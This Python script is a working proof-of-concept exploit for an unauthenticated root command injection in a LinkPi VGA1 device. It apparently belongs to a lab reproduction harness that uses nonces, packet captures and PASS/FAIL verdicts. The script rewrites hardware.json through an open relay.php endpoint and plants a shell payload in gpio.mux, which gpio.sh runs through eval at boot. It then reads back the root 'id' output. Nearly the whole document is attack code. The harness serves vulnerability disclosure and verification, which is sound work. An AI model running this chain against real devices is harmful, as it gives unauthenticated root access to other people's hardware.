#!/usr/bin/env python3
"""VULN-gpiosh-eval-hardware-cmd-injection - LinkPi VGA1 20260930 unauthenticated
root command injection via /link/shell/gpio.sh eval of an attacker-written config
value.

Chain (through the nginx front-end on port 80, no authentication):

  1. POST /link/relay.php  {"url":"conf/saveConfigFile",
                            "data":{"path":"config/hardware.json","data":"..."}}
       -> Link\\Ctx\\Conf::saveConfigFile() file_put_contents("/link/".$path, $data)
       -> attacker rewrites /link/config/hardware.json (keeps the file valid JSON,
          only gpio.mux replaced).
       (relay.php is the unauthenticated dispatcher of CVE-2026-155911.)

  2. /link/shell/init.sh line 19 starts /link/shell/gpio.sh at every boot:
         /link/shell/gpio.sh &
     gpio.sh sources util/hardware.sh (jopen /link/config/hardware.json), reads
     `type = jget gpio.type` -> "himm" -> himmGPIO():

         eval "`jget gpio.mux` > /dev/null"        (gpio.sh line 9)
         eval "`jget gpio.dir` > /dev/null"        (gpio.sh line 10)

     jget gpio.mux prints /link/config/hardware.json's gpio.mux string verbatim;
     eval executes it as shell.  With

         gpio.mux = id > /link/config/<probe>; cat /proc/net/tcp > /link/config/<src>; #

     the line becomes  eval "id > ...; cat ...; # > /dev/null"  -> the injected
     commands run as root (gpio.sh is started by init as root).

  3. Readback: GET /config/<probe>  (nginx /config/ -> /link/config/, unauthenticated)
     -> "uid=0(root) gid=0(root) groups=0(root)".

Trigger timing: the eval runs when gpio.sh starts (boot / init.sh line 19).  In the
lab container gpio.sh is started by a one-line in-container watcher as soon as the
written hardware.json contains the payload (docker exec ... sh /link/shell/gpio.sh);
that is the equivalent of the boot step.  See REPORT §2/§4.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
  - REPRO_NONCE is sent as X-Repro-Nonce on every request (found in the PCAP)
"""
import argparse
import json
import os
import re
import secrets
import socket
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def relay_save(base, path, content):
    payload = json.dumps({"url": "conf/saveConfigFile",
                          "data": {"path": path, "data": content}})
    return http_request(base + "/link/relay.php", method="POST",
                        headers={"Content-Type": "application/json"},
                        data=payload.encode("utf-8"))


def decode_addr(a):
    ip_hex, port_hex = a.split(":")
    raw = bytes.fromhex(ip_hex)
    return ".".join(str(b) for b in raw[::-1]), int(port_hex, 16)


def established_http_peers(proc_tcp_text, local_port=80):
    peers = []
    for line in proc_tcp_text.splitlines():
        f = line.split()
        if len(f) < 4 or not re.fullmatch(r"\d+:", f[0]):
            continue
        try:
            lip, lport = decode_addr(f[1])
            rip, rport = decode_addr(f[2])
        except Exception:
            continue
        if f[3] == "01" and lport == local_port:
            peers.append((lip, lport, rip, rport))
    return peers


class HoldConn:
    """Keep one HTTP keep-alive connection to nginx open while the injected
    `cat /proc/net/tcp` runs, so the snapshot contains an ESTABLISHED :80
    connection from the non-loopback Docker port-forward client."""

    def __init__(self, host, port):
        self.sock = None
        try:
            s = socket.create_connection((host, port), timeout=5)
            s.sendall(("GET /dashboard.php HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
                       % host).encode())
            s.settimeout(3)
            try:
                s.recv(512)
            except Exception:
                pass
            self.sock = s
        except Exception:
            self.sock = None

    def close(self):
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    probe = "gpio_%s.txt" % secrets.token_hex(4)
    srcprobe = "gpio_src_%s.txt" % secrets.token_hex(4)
    checks = Checks()
    evidence_parts = []

    hold = HoldConn(host, port)

    # 1. control: UI is session gated
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # 2. control: probe absent
    st, _, _ = http_request(base + "/config/" + probe)
    checks.add("control: GET /config/%s -> 404 before trigger" % probe, st == 404, "HTTP %s" % st)

    # 3. read the current hardware.json through the unauthenticated /config/ alias
    st, _, body = http_request(base + "/config/hardware.json")
    hw = None
    try:
        hw = json.loads(body) if st == 200 else None
    except Exception:
        hw = None
    ok_read = st == 200 and isinstance(hw, dict) and isinstance(hw.get("gpio"), dict)
    checks.add("read: GET /config/hardware.json (unauthenticated) returns the config JSON",
               ok_read, "HTTP %s keys=%r" % (st, list(hw.keys())[:8] if isinstance(hw, dict) else None))
    if not ok_read:
        finish("UNVERIFIED", "cannot read /config/hardware.json (HTTP %s)" % st)

    # 4. trigger: rewrite hardware.json with a shell payload in gpio.mux
    payload = "id > /link/config/%s; cat /proc/net/tcp > /link/config/%s; #" % (probe, srcprobe)
    hw["gpio"]["mux"] = payload
    st, _, body = relay_save(base, "config/hardware.json", json.dumps(hw))
    checks.add("trigger: POST /link/relay.php conf/saveConfigFile writes /link/config/hardware.json",
               st == 200 and "OK" in body, "HTTP %s body[:80]=%r" % (st, body[:80]))

    # confirm the file is persisted with the payload
    st_r, _, body_r = http_request(base + "/config/hardware.json")
    try:
        persisted = json.loads(body_r).get("gpio", {}).get("mux") == payload
    except Exception:
        persisted = False
    checks.add("persist: GET /config/hardware.json shows the injected gpio.mux",
               st_r == 200 and persisted, "HTTP %s" % st_r)

    # 5. verify: the boot-order watcher starts gpio.sh -> eval of gpio.mux -> commands run
    ok, body = False, ""
    st = 0
    deadline = time.time() + 30
    while time.time() < deadline:
        st, _, body = http_request(base + "/config/" + probe)
        if st == 200 and "uid=0(root)" in body:
            ok = True
            break
        time.sleep(0.3)
    checks.add(("verify: GET /config/%s -> uid=0(root) (gpio.sh eval of gpio.mux)" % probe),
               ok, "HTTP %s body=%r" % (st, (body.strip()[:120] if body else "")))
    if ok:
        evidence_parts.append("GET /config/%s -> %r" % (probe, body.strip()[:60]))

    # 6. source-address evidence from the same injected command.
    # `cat /proc/net/tcp > <src>` may still be running when the probe file first
    # appears (id writes it before cat starts), so poll until the snapshot is non-empty.
    st, body = 0, ""
    deadline = time.time() + 6
    while time.time() < deadline:
        st, _, body = http_request(base + "/config/" + srcprobe)
        if st == 200 and body.strip():
            break
        time.sleep(0.2)
    peers = established_http_peers(body) if st == 200 else []
    nonloop = [p for p in peers if p[2] not in ("127.0.0.1", "0.0.0.0")]
    checks.add("source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer",
               bool(nonloop), "peers=%r" % (peers[:3],))
    if nonloop:
        evidence_parts.append("container-side source %s" % nonloop[0][2])

    hold.close()

    # 7. control: web tier unaffected
    st, hdrs, _ = http_request(base + "/dashboard.php")
    loc = hdrs.get("Location") or hdrs.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st in (301, 302, 303, 307) and "login.php" in loc, "HTTP %s Location=%r" % (st, loc))

    # let dumpcap flush the last exchange to disk before repro-verify stops/archives it
    time.sleep(1.5)

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) or "root command injection via gpio.sh eval")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
